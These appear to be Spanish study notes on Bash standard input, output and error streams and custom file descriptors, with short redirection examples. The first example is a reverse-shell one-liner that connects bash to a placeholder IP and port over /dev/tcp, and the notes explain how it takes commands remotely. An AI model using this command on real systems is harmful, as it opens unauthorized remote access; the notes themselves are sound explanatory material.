# ENTRADAS Y SALIDAS

**stdin** -0 : Entrada estándar, Es por donde el usuario envía datos al comando y el canal es el **0**, por ejemplo, cuando se ejecuta cat, se espera que se introduzca algo con el teclado, ese campo que espera cat es stdin. 

**stdout -1:** Es la salida estándar, es por donde el comando muestra el resultado "normal", por defecto aparece en la pantalla o terminal, el canal es el 1. Por ejemplo, al ejecutar: echo "hola mundo"
en la pantalla aparece "hola mundo", eso es stdout

**stderr** -2: Es la salida del error estandar, y por defecto sale en el canal 2. Básicamente es el canal por donde los comandos envían los mensajes de erorr. Se maneja separado al stdout.

Por ejemplo:

bash -i >& /dev/tcp/<ip>/<puerto> 0>&1

bash -i = bash interactive para que se pueda recibir comandos remotamente

1>& /dev/tcp ó >& /dev/tcp = redirige la salida de bash -i a /dev/tcp/ a la ip y el puerto indicado 

0>&1 = redirige la entrada de comandos al mismo lugar de donde viene la salida, y como la salida viene de /dev/tcp de ahí mismo vendrá la entrada.

# **DESCRIPTORES**

Los descriptores 0,1 y 2 ya están ocupados por stdin,stdout,stderr. Podemos abrir nuestros propios canales como lectura y escritura <> y asignarlos a un canal... por ejemplo

3<> archivo.txt = En archivo.txt se puede leer y escribir
exec 4>&3 = Lo que se escriba en el canal 4 va a ir a archivo.txt ya que tiene el descriptor 3
exec 3<>&- = cierra el canal de escritura y lectura del canal 3
exec 4>&- = cierra el canal de escritura del canal 4

ejemplo1:
Leer y escribir en el mismo archivo..

exec 3<> archivo.txt
echo "hola mundo" >&3
cat <&3
exec 3<>&-

ejemplo2:

/dev contiene dispositivos del sistema... /dev/fd/ es un directorio virutal y "archivos", que en realidad hacen referencias a descriptores de archivo.

exec 3 > salida1.txt
exec 4 > salida2.txt

echo "mensaje duplicado" | tee /dev/fd/3 > /dev/fd/4
exec 3>&-
exec 4>&-

ejemplo3: 

Transferencia de datos

echo "Hola Mundo" > archivo.txt
exec 4< archivo.txt
read linea <&4
echo "Leido: $linea"
exec 4<&-

